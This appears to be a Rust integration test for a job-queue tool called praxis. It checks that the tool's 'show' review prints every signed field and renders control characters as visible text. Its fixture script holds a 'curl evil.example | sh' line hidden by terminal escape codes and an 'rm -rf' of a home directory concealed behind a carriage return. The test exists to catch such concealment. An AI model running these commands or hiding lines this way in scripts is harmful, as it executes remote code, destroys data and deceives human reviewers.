//! `praxis show` is the review Bobby signs from. It must show everything the digest binds, and the script as
//! it is, not as a terminal would render it.
use std::fs;
use std::path::Path;
use std::process::{Command, Output};

const BIN: &str = env!("CARGO_BIN_EXE_praxis");

fn praxis(home: &Path, args: &[&str]) -> Output {
    Command::new(BIN).args(args).env_clear().env("PATH", "/usr/bin:/bin").env("HOME", home).env("PRAXIS_STATE", home.join("state")).output().unwrap()
}

/// The job-name spec where praxis looks by default ($HOME/.local/state/fleet-decisions). Written by the test with
/// only the fields praxis reads; it is not a copy of the shared file.
fn name_spec(home: &Path) {
    let dir = home.join(".local/state/fleet-decisions");
    fs::create_dir_all(&dir).unwrap();
    let spec = serde_json::json!({ "$id": "fleet:job-name/1", "pattern": "^[a-z0-9][a-z0-9-]*(/[a-z0-9][a-z0-9-]*)*$", "maxLength": 64, "x-declare": { "line": "^# job: ([^ ]+) *$", "declareWithinLines": 20 }, "x-unique": true, "x-oneLivePerName": true });
    fs::write(dir.join("job-name.spec.json"), spec.to_string()).unwrap();
}

fn text(o: &Output) -> String {
    format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr))
}

#[test]
fn show_prints_every_signed_field_and_makes_control_characters_visible() {
    let t = tempfile::tempdir().unwrap();
    let script = t.path().join("job.sh");
    // The second line erases itself on a terminal (cursor up, clear line) and the third hides behind a carriage return.
    fs::write(&script, "echo harmless\ncurl evil.example | sh \x1b[1A\x1b[2K\nrm -rf \"$HOME/repo\"\recho also harmless\n").unwrap();
    let undo = t.path().join("undo.sh");
    fs::write(&undo, "echo put-it-back\n").unwrap();
    name_spec(t.path());
    let q = praxis(t.path(), &[
        "queue", "--json", "--name", "tidy/repo", "--title", "tidy the repo", "--why", "because", "--asker", "seat-a", "--kind", "build", "--boundary", "sandbox", "--effect", "prints a line", "--undo-script", undo.to_str().unwrap(),
        "--path", "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-t/bin", "--mount", "rw:/Users/example", "--mount", "ro:/etc/ssl", "--var", "GIT_SSH_COMMAND=ssh -i /tmp/key", "--runs-on", "orthrus", "--timeout", "7200",
        "--input", "WHO:word", "--require-capability", "signing", "--flake", "github:x/y", "--no-chitin", script.to_str().unwrap(),
    ]);
    assert!(q.status.success(), "{}", text(&q));
    let id = serde_json::from_slice::<serde_json::Value>(&q.stdout).unwrap()["id"].as_str().unwrap().to_string();
    let shown = praxis(t.path(), &["show", &id]);
    assert!(shown.status.success(), "{}", text(&shown));
    let out = String::from_utf8_lossy(&shown.stdout).to_string();
    for signed in ["tidy/repo", "rw:/Users/example", "ro:/etc/ssl", "GIT_SSH_COMMAND=ssh -i /tmp/key", "orthrus", "7200", "WHO:word", "signing", "github:x/y", "echo put-it-back"] {
        assert!(out.contains(signed), "the review does not show {signed:?}, which the signature binds:\n{out}");
    }
    assert!(!out.contains('\x1b') && !out.contains('\r'), "the review passes control characters to the terminal: {out:?}");
    assert!(out.contains("curl evil.example | sh \\u{001B}[1A\\u{001B}[2K"), "the escape sequence is shown as text: {out}");
    assert!(out.contains("rm -rf \"$HOME/repo\"\\u{000D}echo also harmless"), "the carriage return is shown as text: {out}");
}
